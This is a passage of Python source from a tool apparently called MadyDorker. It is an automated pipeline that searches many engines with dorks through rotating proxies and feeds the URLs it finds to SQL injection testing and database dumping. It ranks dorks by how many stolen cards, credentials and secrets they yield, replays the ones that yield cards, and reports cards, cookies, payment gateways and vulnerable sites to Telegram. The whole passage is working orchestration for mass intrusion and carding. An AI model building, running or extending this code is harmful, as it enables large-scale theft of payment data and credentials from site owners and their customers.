        # v10g: Clear per-domain timeout cooldowns at cycle start so domains
        # that timed out last cycle get a fresh shot next cycle.
        self._domain_timeout_cooldown = {}

        # v10k: Reset stale engine block states from the previous cycle.
        # Engines whose cooldown has already expired kept their BLOCKED/COOLDOWN
        # status indefinitely — causing 9 engines to appear blocked on cycle start.
        if hasattr(self.searcher, 'health'):
            self.searcher.health.reset_for_new_cycle()

        # Periodic cleanup: remove processed URL entries older than dedup_ttl_days
        _dedup_ttl = getattr(self.config, 'dedup_ttl_days', 3)
        _cleanup_every = getattr(self.config, 'dedup_cleanup_every_n_cycles', 1)
        if self.cycle_count % max(_cleanup_every, 1) == 1:
            try:
                self.db.cleanup_old_processed_urls(max_age_days=_dedup_ttl)
                logger.debug(f"Cleaned up processed URLs older than {_dedup_ttl} days")
            except Exception as e:
                logger.debug(f"cleaning up old processed URLs: {e}")
            try:
                self.db.purge_old_scan_history(max_age_days=14)
                logger.debug("Purged old scan history entries")
            except Exception as e:
                logger.debug(f"purging old scan history: {e}")
            try:
                _sd_max = getattr(self.config, 'seen_domains_max_age_hours', 72)
                if _sd_max > 0:
                    self.db.prune_seen_domains(_sd_max)
                    self.seen_domains = self.db.get_seen_domains()
            except Exception as e:
                logger.debug(f"pruning seen_domains: {e}")
            try:
                _fu_max = getattr(self.config, 'failed_urls_max_age_hours', 48)
                if _fu_max > 0:
                    self.db.prune_failed_urls(_fu_max)
            except Exception as e:
                logger.debug(f"pruning failed_urls: {e}")

        # --- v7.9: Use master dork pool (stable across cycles) ---
        # Refresh pool periodically to incorporate new scoring/patterns
        _pool_refresh_every = getattr(self.config, 'pool_refresh_cycles', 10)
        _needs_refresh = (
            not hasattr(self, '_master_dork_pool')
            or self._master_dork_pool is None
            or (_pool_refresh_every > 0 and self.cycle_count % _pool_refresh_every == 0)
        )

        if dorks is not None:
            # Explicit dorks passed (e.g. from /target command) — use as-is
            pass
        elif category:
            dorks = await asyncio.to_thread(
                lambda: self.generator.generate_targeted(category, max_count=500)
            )
        else:
            if _needs_refresh:
                await self._build_master_dork_pool()
                logger.info(f"[DorkPool] Pool refreshed at cycle {self.cycle_count} "
                           f"({len(self._master_dork_pool)} dorks)")
            dorks = self._master_dork_pool

        # CRITICAL FIX #2: Validate all dorks before using them
        original_count = len(dorks)
        dorks = [d for d in dorks if validate_dork(d)]
        if len(dorks) < original_count:
            logger.warning(f"Filtered out {original_count - len(dorks)} invalid dorks "
                          f"({len(dorks)} valid remaining)")

        # Per-cycle lightweight injections: top-scorers and card-replay dorks
        # These go at the FRONT of cycle_dorks (below) — not modifying master pool
        _cycle_priority_dorks: List[str] = []
        try:
            top_db_dorks = self.db.get_top_dorks(limit=30)
            if top_db_dorks:
                top_strs = [d[0] for d in top_db_dorks if d[1] > 5.0]
                existing = set(dorks)
                new_top = [d for d in top_strs if d not in existing]
                if new_top:
                    _cycle_priority_dorks.extend(new_top)
                    logger.info(f"Injected {len(new_top)} top-scoring dorks for this cycle")
        except Exception as e:
            logger.debug(f"Top dork injection error: {e}")

        try:
            card_dorks = self.db.get_card_yielding_dorks(limit=20)
            if card_dorks:
                existing = set(dorks)
                card_new = [d for d in card_dorks if d not in existing]
                card_replay = [d for d in card_dorks if d in existing]
                _cycle_priority_dorks.extend(card_new + card_replay)
                if card_new or card_replay:
                    logger.info(
                        f"Card replay: {len(card_new)} new + "
                        f"{len(card_replay)} replayed card-yielding dorks"
                    )
        except Exception as e:
            logger.debug(f"Card dork replay error: {e}")

        # --- Per-cycle dork batching: slice from master pool + prepend priority ---
        _dorks_per_cycle = getattr(self.config, "dorks_per_cycle", 500)
        if _dorks_per_cycle > 0 and len(dorks) > _dorks_per_cycle:
            # v7.9: Rotate through the STABLE master pool
            start_idx = self._dork_offset % len(dorks)
            end_idx = start_idx + _dorks_per_cycle
            if end_idx <= len(dorks):
                cycle_dorks = dorks[start_idx:end_idx]
            else:
                # Wrap around
                cycle_dorks = dorks[start_idx:] + dorks[: end_idx - len(dorks)]
            self._dork_offset = end_idx % len(dorks)
            logger.info(
                f"Dork batch: {start_idx}→{end_idx} of {len(dorks)} "
                f"({_dorks_per_cycle} this cycle, offset advancing)"
            )
        else:
            cycle_dorks = dorks

        # Prepend per-cycle priority dorks (top-scorers + card replay)
        if _cycle_priority_dorks:
            cycle_dorks = _cycle_priority_dorks + cycle_dorks
            logger.info(f"Prepended {len(_cycle_priority_dorks)} priority dorks to cycle")

        # Compute dork list fingerprint for checkpoint validation
        import hashlib as _hl

        dork_hash = _hl.md5("|".join(cycle_dorks[:20]).encode()).hexdigest()[:12]

        # Check for resume checkpoint from previous crash/reboot
        resume_index = 0
        checkpoint = self.db.get_dork_checkpoint()
        if checkpoint and checkpoint.get("dork_hash") == dork_hash:
            resume_index = checkpoint.get("dork_index", 0)
            if resume_index > 0 and resume_index < len(cycle_dorks):
                logger.info(
                    f"Resuming from dork {resume_index}/{len(cycle_dorks)} (checkpoint)"
                )
                await self._send_progress(
                    f"⏩ <b>Resuming</b> from dork {resume_index}/{len(cycle_dorks)} (saved checkpoint)"
                )
            else:
                resume_index = 0

        # Per-cycle limits
        _cycle_max_time = getattr(self.config, "cycle_max_time", 3600)
        _cycle_max_urls = getattr(self.config, "cycle_max_urls", 300)

        logger.info(
            f"Processing {len(cycle_dorks)} dorks this cycle "
            f"(time limit: {_cycle_max_time}s, URL cap: {_cycle_max_urls or 'unlimited'})"
        )
        await self._send_progress(
            f"🔄 <b>Cycle {self.cycle_count}</b> — {len(cycle_dorks)}/{len(dorks)} dorks\n"
            f"\n"
            f"⏱ Time limit:  {_cycle_max_time}s\n"
            f"🔗 URL cap:     {_cycle_max_urls or '∞'}\n"
            f"⚡ Workers:     {self.config.concurrent_url_limit}"
        )

        cycle_urls_found = 0
        _consecutive_zero_batches = 0  # v10f: track batches returning 0 URLs for global backoff
        cycle_urls_processed = 0  # Track URLs actually processed for cap
        cycle_findings = []  # Use list for thread-safe counting
        cycle_results = []
        cycle_cookies = 0

        # --- v7.0 Step 9: Producer-Consumer Pipeline ---
        # Start persistent consumer workers that pull URLs from a shared queue.
        # The dork search loop (producer) feeds URLs into the queue.
        # Consumers process URLs concurrently — search never blocks on slow dump operations.
        _num_consumers = min(self.config.concurrent_url_limit, 80)  # v10j: hard cap 500 → 80 — OOM fix
        _url_queue = asyncio.Queue(maxsize=_num_consumers * 4)  # backpressure
        _consumer_counter = []  # track how many URLs consumers processed
        _dork_url_map_cycle = {}  # shared across batches for outcome scoring

        consumer_tasks = []
        for cid in range(_num_consumers):
            t = asyncio.create_task(
                self._url_consumer_worker(
                    cid, _url_queue, cycle_results, cycle_findings,
                    _consumer_counter, _dork_url_map_cycle,
                )
            )
            consumer_tasks.append(t)

        logger.info(f"[ProdCon] Started {_num_consumers} consumer workers, queue capacity {_url_queue.maxsize}")

        # v7.9: Store on self so start()'s except handler can clean up on crash
        self._active_consumer_tasks = consumer_tasks
        self._active_url_queue = _url_queue
        self._active_num_consumers = _num_consumers

        _prev_results_len = 0  # Track cycle_results index for per-batch dork scoring

        # v7.9: Wrap search loop in try/finally to always shut down consumers
        # --- Parallel dork search: batch N dork searches concurrently ---
        _dork_batch_size = getattr(self.config, 'dork_batch_size', 5)

        for batch_start in range(0, len(cycle_dorks), _dork_batch_size):
            if not self.running:
                logger.info("Pipeline stopped, breaking cycle")
                break
            if self.skip_cycle:
                logger.info(
                    f"Cycle skipped at dork {batch_start}/{len(cycle_dorks)} — moving to next cycle"
                )
                break

            batch_end = min(batch_start + _dork_batch_size, len(cycle_dorks))
            dork_batch = cycle_dorks[batch_start:batch_end]

            # --- Pre-batch checks (time/URL cap) ---
            elapsed = asyncio.get_event_loop().time() - cycle_start_time
            if _cycle_max_time > 0 and elapsed >= _cycle_max_time:
                logger.info(
                    f"Cycle time limit reached ({_cycle_max_time}s) at dork "
                    f"{batch_start}/{len(cycle_dorks)} — advancing to next cycle"
                )
                await self._send_progress(
                    f"⏱ <b>Time limit</b> ({_cycle_max_time}s) reached at dork "
                    f"{batch_start}/{len(cycle_dorks)} — moving to next cycle"
                )
                break

            if _cycle_max_urls > 0 and cycle_urls_processed >= _cycle_max_urls:
                logger.info(
                    f"Cycle URL cap reached ({_cycle_max_urls}) at dork "
                    f"{batch_start}/{len(cycle_dorks)} — advancing to next cycle"
                )
                await self._send_progress(
                    f"🔗 <b>URL cap</b> ({_cycle_max_urls}) reached at dork "
                    f"{batch_start}/{len(cycle_dorks)} — moving to next cycle"
                )
                break

            # Skip dorks before checkpoint resume point
            effective_batch = []
            for bi, dork in enumerate(dork_batch):
                global_idx = batch_start + bi
                if global_idx < resume_index:
                    continue
                effective_batch.append((global_idx, dork))

            if not effective_batch:
                continue

            # Checkpoint + stats for first dork in batch
            first_idx = effective_batch[0][0]
            self.reporter.stats.dorks_processed += len(effective_batch)
            if first_idx % 10 == 0:
                try:
                    self.db.save_dork_checkpoint(
                        self.cycle_count, first_idx, dork_hash,
                        dork_offset=getattr(self, '_dork_offset', 0),
                    )
                except Exception as e:
                    logger.debug(f"saving dork checkpoint: {e}")

            # Progress update every 50 dorks
            if (first_idx + 1) % 50 == 0 or (batch_start == 0):
                _elapsed_min = (asyncio.get_event_loop().time() - cycle_start_time) / 60
                await self._send_progress(
                    f"⏳ Dork <b>{first_idx + 1}/{len(cycle_dorks)}</b>\n"
                    f"🌐 URLs scanned: {cycle_urls_processed}/{_cycle_max_urls or '∞'}\n"
                    f"🎯 Findings: {len(cycle_findings)}\n"
                    f"⏱ Elapsed: {_elapsed_min:.0f}m"
                )
                await asyncio.sleep(0)

            if first_idx + 1 == 50 and cycle_urls_found == 0:
                await self._send_progress(
                    "⚠️ First 50 dorks returned 0 URLs. "
                    "Search engines may be rate-limiting or proxies may be dead."
                )

            # === PARALLEL DORK SEARCH ===
            # Search all dorks in this batch concurrently
            # v7.0: 15 engines per dork (was 5) — 3× wider search coverage
            _parallel_engines = getattr(self.config, 'parallel_engine_count', 15)
            _randomize_page = getattr(self.config, 'search_page_randomize', True)

            async def _search_one_dork(dork_text):
                try:
                    # v7.1: Check dork result cache first (avoid re-fetching from search engines)
                    import hashlib as _hl
                    _dk_hash = _hl.md5(dork_text.encode()).hexdigest()
                    _cached = self.db.get_cached_dork_urls(_dk_hash, "all", max_age_hours=48)
                    if _cached:
                        logger.debug(f"Dork cache hit: {len(_cached)} URLs for {dork_text[:40]}")
                        return _cached
                    
                    results = await self.searcher.search(
                        dork_text, self.config.results_per_dork,
                        parallel_engines=_parallel_engines,
                        randomize_page=_randomize_page,
                    )
                    
                    # v7.1: Cache the results
                    if results:
                        try:
                            self.db.cache_dork_urls(_dk_hash, "all", results[:200])
                        except Exception:
                            pass  # Cache is best-effort
                    
                    return results
                except Exception as e:
                    logger.debug(f"Search error for dork: {e}")
                    return []

            search_tasks = [_search_one_dork(d) for _, d in effective_batch]
            search_results = await asyncio.gather(*search_tasks, return_exceptions=True)

            # Collect all URLs from the batch, deduplicate/filter
            all_batch_urls = []
            _dork_url_map = {}  # v5.0: Track which dork produced which URLs for outcome scoring
            for (global_idx, dork), raw_urls in zip(effective_batch, search_results):
                if isinstance(raw_urls, Exception):
                    self._track_error("search", str(raw_urls)[:200])
                    continue

                urls = raw_urls or []

                # Decode HTML entities in URLs (search engines return &amp; instead of &)
                urls = [html_module.unescape(u) for u in urls]

                # v3.6.6: Normalize URLs to deduplicate tracking-param variants
                _seen_normalized = set()
                _deduped_urls = []
                for u in urls:
                    norm = normalize_url(u)
                    if norm not in _seen_normalized:
                        _seen_normalized.add(norm)
                        _deduped_urls.append(u)
                urls = _deduped_urls

                # Update dork scorer
                if hasattr(self.searcher, "dork_scorer") and self.searcher.dork_scorer:
                    self.searcher.dork_scorer.record(dork, len(urls))
                
                # v5.0: Update DB dork score with URL count
                try:
                    self.db.update_dork_score(dork, len(urls))
                except Exception as _exc:
                    logger.debug(f"Suppressed Exception: {_exc}")
                    pass

                if not urls:
                    continue

                # Filter URLs
                _revisit_hours = getattr(self.config, "domain_revisit_hours", 24)
                _url_dedup = getattr(self.config, "url_dedup_enabled", True)
                _max_retries = getattr(self.config, "max_url_retries", 3)
                _smart_cooldown = getattr(self.config, "smart_domain_cooldown", True)
                _cd_clean = getattr(self.config, "domain_cooldown_clean_hours", 1.0)
                _cd_error = getattr(self.config, "domain_cooldown_error_hours", 6.0)
                _cd_finding = getattr(self.config, "domain_cooldown_finding_hours", 0.0)
                _skip_reasons = {"dedup": 0, "cooldown": 0, "blacklist": 0, "max_retries": 0, "non_store": 0, "endpoint_dup": 0}

                filtered_urls = []
                for url in urls:
                    if self._should_skip_url(url):
                        _skip_reasons["blacklist"] += 1
                        continue
                    domain = urlparse(url).netloc
                    # v7.0 C.4: Endpoint fingerprint dedup — cheap in-memory check first
                    _ep_fp = _endpoint_fingerprint(url)
                    if _ep_fp in self._endpoint_fps:
                        _skip_reasons["endpoint_dup"] += 1
                        continue
                    # v3.6.6: Use normalized URL for dedup check (DB I/O)
                    _norm_url = normalize_url(url)
                    if _url_dedup and self.db.is_url_processed(_norm_url):
                        _skip_reasons["dedup"] += 1
                        continue
                    # v6.2: Smart domain cooldown — scale by scan result
                    _use_flat_cd = True
                    if _smart_cooldown and hasattr(self.db, 'get_smart_domain_cooldown'):
                        try:
                            _cd_hours = self.db.get_smart_domain_cooldown(
                                domain, clean_hours=_cd_clean,
                                error_hours=_cd_error, finding_hours=_cd_finding,
                            )
                            if _cd_hours > 0 and self.db.is_domain_on_cooldown(domain, _cd_hours):
                                _skip_reasons["cooldown"] += 1
                                continue
                            _use_flat_cd = False
                        except Exception:
                            pass  # Fall through to flat cooldown
                    if _use_flat_cd and self.db.is_domain_on_cooldown(domain, _revisit_hours):
                        _skip_reasons["cooldown"] += 1
                        continue
                    if (
                        hasattr(self.db, "get_url_fail_count")
                        and self.db.get_url_fail_count(url) >= _max_retries
                    ):
                        _skip_reasons["max_retries"] += 1
                        continue
                    # Store-relevance filter (cards_only mode)
                    if getattr(self.config, 'cards_only_reporting', False):
                        if not self._is_store_relevant(url):
                            _skip_reasons["non_store"] += 1
                            continue
                    filtered_urls.append(url)
                    # v7.0 C.4: register fingerprint
                    if len(self._endpoint_fps) < self._ENDPOINT_FP_MAX:
                        self._endpoint_fps.add(_ep_fp)

                skipped_total = sum(_skip_reasons.values())
                if skipped_total > 0:
                    reasons = ", ".join(f"{k}={v}" for k, v in _skip_reasons.items() if v > 0)
                    logger.info(f"Filtered {skipped_total}/{len(urls)} URLs — {reasons}")

                # v9.4: Negative dork scoring — penalize dorks that return mostly blacklisted/useless URLs
                if len(urls) >= 3:  # Only score dorks with enough data
                    _blacklist_rate = (_skip_reasons["blacklist"] + _skip_reasons["non_store"]) / len(urls)
                    if _blacklist_rate > 0.80:
                        # 80%+ of results are garbage — penalize this dork heavily
                        try:
                            self.db.update_dork_score(dork, 0, vulns=-2, cards=0, secrets=0, creds=0)
                            if hasattr(self.searcher, "dork_scorer") and self.searcher.dork_scorer:
                                self.searcher.dork_scorer.record_outcome(dork, vulns=-2, cards=0, secrets=0, creds=0)
                            logger.debug(f"Dork penalized (blacklist_rate={_blacklist_rate:.0%}): {dork[:60]}")
                        except Exception:
                            pass  # Don't crash on scoring errors

                if filtered_urls:
                    logger.info(
                        f"[{global_idx + 1}/{len(cycle_dorks)}] Dork: {dork[:60]}... → {len(filtered_urls)} new URLs"
                    )
                    all_batch_urls.extend(filtered_urls)
                    # v5.0: Track dork→URL mapping for outcome scoring
                    for fu in filtered_urls:
                        _dork_url_map[fu] = dork

            if not all_batch_urls:
                # v10f: Global backoff when engines are all rate-limited
                _consecutive_zero_batches += 1
                if _consecutive_zero_batches >= 5:
                    _backoff = min(30 * (_consecutive_zero_batches - 4), 120)
                    logger.warning(f"[Search] {_consecutive_zero_batches} consecutive empty batches — backing off {_backoff}s")
                    await asyncio.sleep(_backoff)
                else:
                    await asyncio.sleep(2.0)  # v10f: was 0.2s, too aggressive when rate-limited
                continue

            # Sort by priority score (high-value params first)
            all_batch_urls.sort(
                key=lambda u: self._score_url_priority(u), reverse=True
            )

            # v9.6: LLM re-ranking of ambiguous URLs
            try:
                all_batch_urls = await self._llm_rescore_urls(all_batch_urls)
            except Exception as _llm_err:
                logger.debug(f"[LLM] URL rescore skipped: {_llm_err}")

            # v6.2: Wayback mining — supplement URLs with historical endpoints (expanded)
            _wb_limit = getattr(self.config, 'wayback_urls_per_batch', 50)
            if self.wayback_miner:
                try:
                    domains_in_batch = set()
                    for u in all_batch_urls[:30]:
                        from urllib.parse import urlparse as _wp
                        _d = _wp(u).hostname
                        if _d:
                            domains_in_batch.add(_d)
                    _wb_added = 0
                    for domain in list(domains_in_batch)[:8]:
                        if _wb_added >= _wb_limit:
                            break
                        async with aiohttp.ClientSession() as _wb_session:
                            wb_result = await self.wayback_miner.mine(domain, _wb_session)
                        if wb_result and wb_result.param_urls:
                            new_urls = [wu for wu in wb_result.param_urls[:50]
                                       if wu not in self.seen_urls and wu not in all_batch_urls]
                            if new_urls:
                                _take = min(len(new_urls), _wb_limit - _wb_added)
                                all_batch_urls.extend(new_urls[:_take])
                                _wb_added += _take
                                logger.info(f"[WAYBACK] Added {_take} historical param URLs from {domain}")
                        elif wb_result and wb_result.urls:
                            new_urls = [wu for wu in wb_result.urls[:50]
                                       if wu not in self.seen_urls and wu not in all_batch_urls]
                            if new_urls:
                                _take = min(len(new_urls), _wb_limit - _wb_added)
                                all_batch_urls.extend(new_urls[:_take])
                                _wb_added += _take
                                logger.info(f"[WAYBACK] Added {_take} historical URLs from {domain}")
                    # v9.11: Report wayback mining summary to Telegram
                    if _wb_added > 0:
                        try:
                            await self._send_progress(
                                f"📜 <b>Wayback Mining:</b> +{_wb_added} historical URLs supplemented"
                            )
                        except Exception:
                            pass
                except Exception as e:
                    logger.debug(f"Wayback mining error: {e}")

            # v5.0: Domain intelligence profiling
            if self.domain_intel:
                try:
                    _profiled_domains = getattr(self, '_profiled_domains', set())
                    for u in all_batch_urls[:5]:
                        from urllib.parse import urlparse as _dp
                        _d = _dp(u).hostname
                        if _d and _d not in _profiled_domains:
                            _profiled_domains.add(_d)
                            profile = await self.domain_intel.profile(
                                _d, session=None
                            )
                            if profile and profile.risk_score > 0.6:
                                logger.info(
                                    f"[INTEL] {_d}: risk={profile.risk_score:.2f} "
                                    f"tech={profile.technologies[:3]} cms={profile.cms}"
                                )
                                # v9.11: Report high-risk domain intel to Telegram
                                try:
                                    _tech_str = ", ".join(profile.technologies[:5]) if profile.technologies else "unknown"
                                    _cms_str = profile.cms or "unknown"
                                    await self._report_dedup(
                                        f"https://{_d}/", "domain_intel", _d,
                                        f"🕵️ <b>Domain Intelligence</b>\n\n"
                                        f"<b>Domain:</b>   <code>{_d}</code>\n"
                                        f"<b>Risk:</b>     {'🔴' if profile.risk_score > 0.8 else '🟡'} {profile.risk_score:.0%}\n"
                                        f"<b>Tech:</b>     {_tech_str}\n"
                                        f"<b>CMS:</b>      {_cms_str}",
                                    )
                                except Exception:
                                    pass
                    self._profiled_domains = _profiled_domains
                except Exception as e:
                    logger.debug(f"Domain intel error: {e}")

            # v5.0: Memory bounds check
            if self.memory_monitor:
                self.memory_monitor.trim_if_needed(caches={
                    "seen_urls": self.seen_urls if hasattr(self, 'seen_urls') and isinstance(self.seen_urls, set) else set(),
                    "_profiled_domains": getattr(self, '_profiled_domains', set()),
                })

            cycle_urls_found += len(all_batch_urls)
            _consecutive_zero_batches = 0  # v10f: reset on success

            # Notify when URLs found
            if len(all_batch_urls) >= 5:
                await self._send_progress(
                    f"🔗 Batch {batch_start//(_dork_batch_size)+1}: <b>{len(all_batch_urls)} new URLs</b> "
                    f"from {len(effective_batch)} dorks"
                )

            # Enforce per-cycle URL cap
            urls_remaining = len(all_batch_urls)
            if _cycle_max_urls > 0:
                urls_remaining = min(
                    urls_remaining,
                    _cycle_max_urls - cycle_urls_processed,
                )
                if urls_remaining <= 0:
                    break
                all_batch_urls = all_batch_urls[:urls_remaining]

            # --- v7.0 Step 9: Feed URLs into consumer queue (producer side) ---
            # Drain priority queue first — high-value URLs get processed first
            _priority_urls = []
            while not self._priority_queue.empty():
                try:
                    item = self._priority_queue.get_nowait()
                    _purl = item.get('url', '') if isinstance(item, dict) else str(item)
                    if _purl and _purl not in self.seen_urls:
                        _priority_urls.append(_purl)
                except Exception:
                    break
            if _priority_urls:
                logger.info(f"[PriorityQ] Injecting {len(_priority_urls)} high-value URLs into queue")

            # Merge dork→URL mapping into cycle-level map for outcome scoring
            _dork_url_map_cycle.update(_dork_url_map)

            # Feed priority URLs first, then regular batch URLs into consumer queue
            # v7.2: Sort batch URLs by priority score (higher = processed first)
            try:
                all_batch_urls = sorted(
                    all_batch_urls,
                    key=lambda _u: self._score_url_priority(_u),
                    reverse=True,
                )
            except Exception:
                pass  # Fall back to original order on any error
            _batch_fed = 0
            for url in _priority_urls + list(all_batch_urls):
                if not self.running:
                    break
                await _url_queue.put(url)  # backpressure: blocks if queue is full
                _batch_fed += 1

            # Wait for ALL URLs in this batch to be consumed and processed
            if _batch_fed:
                await _url_queue.join()
                cycle_urls_processed = len(_consumer_counter)

                # v5.0: Outcome-based dork scoring — only score NEW results from this batch
                _batch_results_snapshot = cycle_results[_prev_results_len:]
                _prev_results_len = len(cycle_results)
                try:
                    _dork_outcomes = {}
                    for result in _batch_results_snapshot:
                        if not isinstance(result, dict):
                            continue
                        url = result.get("url", "")
                        dork = _dork_url_map_cycle.get(url)
                        if not dork:
                            continue
                        if dork not in _dork_outcomes:
                            _dork_outcomes[dork] = {"vulns": 0, "cards": 0, "secrets": 0, "creds": 0}
                        o = _dork_outcomes[dork]
                        o["vulns"] += len(result.get("sqli", []))
                        for d in result.get("dumps", []):
                            o["cards"] += d.get("cards", 0)
                            o["creds"] += d.get("creds", d.get("credentials", 0))
                        o["secrets"] += len(result.get("secrets", []))

                    for dork, o in _dork_outcomes.items():
                        if o["vulns"] or o["cards"] or o["secrets"] or o["creds"]:
                            self.db.update_dork_score(
                                dork, 0,
                                vulns=o["vulns"], cards=o["cards"],
                                secrets=o["secrets"], creds=o["creds"]
                            )
                            # v7.0 Step 6: Feed outcomes to in-memory DorkScorer
                            if hasattr(self.searcher, "dork_scorer") and self.searcher.dork_scorer:
                                self.searcher.dork_scorer.record_outcome(
                                    dork,
                                    vulns=o["vulns"], cards=o["cards"],
                                    secrets=o["secrets"], creds=o["creds"],
                                )
                except Exception as e:
                    logger.debug(f"Dork outcome scoring error: {e}")

            # Brief delay between dork batches (much shorter than per-dork delay)
            delay = random.uniform(
                self.config.search_delay_min,
                self.config.search_delay_max,
            )
            await asyncio.sleep(delay)

        # --- v7.9: ALWAYS shut down consumer workers ---
        # This runs after for-loop completes normally or via break.
        # For unhandled exceptions, the start() try/except catches them,
        # which is why we also store _active_consumers for cleanup.
        self._active_consumer_tasks = None
        self._active_url_queue = None
        for _ in range(_num_consumers):
            try:
                await _url_queue.put(self._URL_QUEUE_SENTINEL)
            except Exception:
                pass
        await asyncio.gather(*consumer_tasks, return_exceptions=True)
        logger.info(
            f"[ProdCon] All {_num_consumers} consumers shut down — "
            f"{len(_consumer_counter)} URLs processed"
        )

        # Save state after cycle
        self._save_state()

        # Clear checkpoint — cycle completed fully
        try:
            self.db.clear_dork_checkpoint()
        except Exception as e:
            logger.debug(f"clearing dork checkpoint: {e}")

        # Count cookies found this cycle
        cookie_count = self.db.get_cookie_count() if hasattr(self, "db") else 0
        b3_count = len(self.db.get_b3_cookies()) if hasattr(self, "db") else 0

        cycle_elapsed = asyncio.get_event_loop().time() - cycle_start_time
        _urls_per_min = cycle_urls_processed / max(cycle_elapsed / 60, 0.1)

        # v7.0 Step 6: Log DorkScorer outcome summary at cycle end
        _dork_scorer_line = ""
        if hasattr(self.searcher, "dork_scorer") and self.searcher.dork_scorer:
            _ds = self.searcher.dork_scorer.get_outcome_summary()
            if _ds.get("with_outcomes", 0):
                _dork_scorer_line = (
                    f"\n📊 DorkScorer: {_ds['tracked_dorks']} tracked | "
                    f"{_ds['with_outcomes']} productive | "
                    f"V:{_ds['total_vulns']} C:{_ds['total_cards']} "
                    f"S:{_ds['total_secrets']} Cr:{_ds['total_creds']}"
                )

        summary = (
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"✅ <b>Cycle {self.cycle_count} Complete</b> ({cycle_elapsed / 60:.1f}m)\n\n"
            f"<b>Dorks:</b>     {len(cycle_dorks)}/{len(dorks)}\n"
            f"<b>URLs:</b>      {cycle_urls_processed} ({_urls_per_min:.1f}/min)\n"
            f"<b>Findings:</b>  {len(cycle_findings)}\n\n"
            f"<b>Totals (all cycles):</b>\n"
            f"  🌐 Scanned: {self.urls_scanned}\n"
            f"  🔑 Gateways: {len(self.found_gateways)}\n"
            f"  💉 SQLi: {len(self.vulnerable_urls)}\n"
            f"  💳 Cards: {len(self.found_cards)}\n"
            f"  🍪 Cookies: {cookie_count}  |  🔵 B3: {b3_count}"
            f"{_dork_scorer_line}\n"
            f"━━━━━━━━━━━━━━━━━━━━"
        )
        # Append error summary if any errors occurred
        err_summary = self._get_error_summary()
        if err_summary:
            summary += f"\n\n{err_summary}"
        await self._send_progress(summary)
        logger.info(
            f"=== CYCLE {self.cycle_count} COMPLETE ({cycle_elapsed / 60:.1f}m) — "
            f"{cycle_urls_processed} URLs processed ({_urls_per_min:.1f}/min), "
            f"{len(self.found_gateways)} gateways, "
            f"{len(self.vulnerable_urls)} SQLi vulns, "
            f"{self._cycle_errors} errors ==="
        )

    async def _check_proxy_health(self):
        """Async proxy connectivity check — called once at start()."""
        if not self._proxy_check_needed or not self._proxy_test_str:
            return
        try:
            proc = await asyncio.create_subprocess_exec(
                'curl', '-s', '-o', '/dev/null', '-w', '%{http_code}',
                '-x', self._proxy_test_str, '--connect-timeout', '5',
                'https://www.bing.com/search?q=test',
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE,
            )
            try:
                _stdout, _ = await asyncio.wait_for(proc.communicate(), timeout=10)
                _code = _stdout.decode().strip()
            except asyncio.TimeoutError:
                try:
                    proc.kill()
                except ProcessLookupError as _exc:
                    logger.trace(f"Suppressed ProcessLookupError: {_exc}")
                    pass
                _code = '000'
            if _code == '000' or _code == '':
                logger.warning(f"⚠️  PROXY UNREACHABLE (HTTP {_code}) — falling back to direct connections")
                self._proxy_healthy = False
                self.searcher.proxies = []
                self.searcher.proxy_manager = None
                self.proxy_manager = None
            else:
                logger.info(f"✅ Proxy check passed (HTTP {_code})")
        except Exception as e:
            logger.warning(f"⚠️  Proxy health check failed: {e} — falling back to direct")
            self._proxy_healthy = False
            self.searcher.proxies = []
            self.searcher.proxy_manager = None
            self.proxy_manager = None
        finally:
            self._proxy_check_needed = False

    async def start(self):
        """Start the full pipeline in continuous mode."""
        if self.running:
            return

        self.running = True
        self.start_time = datetime.now()

        logger.info(f"🚀 MadyDorker v{VERSION} Starting...")

        # v4.2: Async proxy health check (moved from __init__)
        await self._check_proxy_health()

        # Start proxy manager (load files, health check, background tasks)
        if self.proxy_manager:
            await self.proxy_manager.start(
                initial_health_check=self.config.proxy_health_check
            )
            if self.proxy_manager.has_proxies:
                logger.info(
                    f"🔄 Proxies: {self.proxy_manager.alive_count}/{self.proxy_manager.total} alive"
                )
                # v10k: Flush port-8800 proxies — they appear "Alive" in the CSV but
                # return 503/404 in practice (dead SearXNG-style endpoints).
                # The health checker can revive any that start responding later.
                flushed_8800 = self.proxy_manager.pool.flush_by_port(8800)
                if flushed_8800:
                    logger.info(
                        f"[Proxy] Flushed {flushed_8800} dead :8800 proxies "
                        f"({self.proxy_manager.alive_count}/{self.proxy_manager.total} alive remaining)"
                    )

        # v7.9: All startup work inside try block to prevent silent death
        status_task = None
        export_task = None
        pay_discover_task = None

        try:
            # v7.9: Build master dork pool ONCE — persists across cycles
            total_pool = await self._build_master_dork_pool()
            per_cycle = getattr(self.config, "dorks_per_cycle", 500)

            # Send startup notification
            proxy_status = "Disabled"
            if self.proxy_manager and self.proxy_manager.has_proxies:
                proxy_status = (
                    f"{self.proxy_manager.alive_count}/{self.proxy_manager.total} alive"
                )

            engines = self.config.engines
            _cycle_max_time = getattr(self.config, "cycle_max_time", 3600)
            _cycle_max_urls = getattr(self.config, "cycle_max_urls", 300)
            await self.reporter.report_startup(
                {
                    "Total Dork Pool": f"{total_pool:,}",
                    "Dorks Per Cycle": f"{per_cycle:,}",
                    "Cycle Time Limit": f"{_cycle_max_time}s",
                    "Cycle URL Cap": f"{_cycle_max_urls}",
                    "Concurrent URLs": self.config.concurrent_url_limit,
                    "Engines": f"{len(engines)} ({', '.join(engines)})",
                    "Search Delay": f"{self.config.search_delay_min}-{self.config.search_delay_max}s",
                    "Cycle Delay": f"{self.config.cycle_delay}s",
                    "Proxies": proxy_status,
                    "SQLi": "Enabled" if self.config.sqli_enabled else "Disabled",
                    "Dumper": "Enabled" if self.config.dumper_enabled else "Disabled",
                    "WAF Detection": "Enabled"
                    if self.config.waf_detection_enabled
                    else "Disabled",
                    "Secrets": "Enabled"
                    if self.config.secret_extraction_enabled
                    else "Disabled",
                }
            )

            await self._send_progress(
                f"🚀 <b>Pipeline Started!</b>\n"
                f"Dork Pool: {total_pool:,} | Per Cycle: {per_cycle:,} dorks\n"
                f"⏱ Cycle limit: {_cycle_max_time}s | 🔗 URL cap: {_cycle_max_urls}\n"
                f"Engines: {len(engines)} | Concurrent: {self.config.concurrent_url_limit} URLs\n"
                f"Generating dorks and starting cycle..."
            )

            # Start status reporter and hourly export
            status_task = asyncio.create_task(self._status_loop())
            export_task = asyncio.create_task(self._export_loop())

            # v3.3: Start autonomous payment discovery loop
            if self.payment_discoverer:
                pay_discover_task = asyncio.create_task(self._payment_discovery_loop())
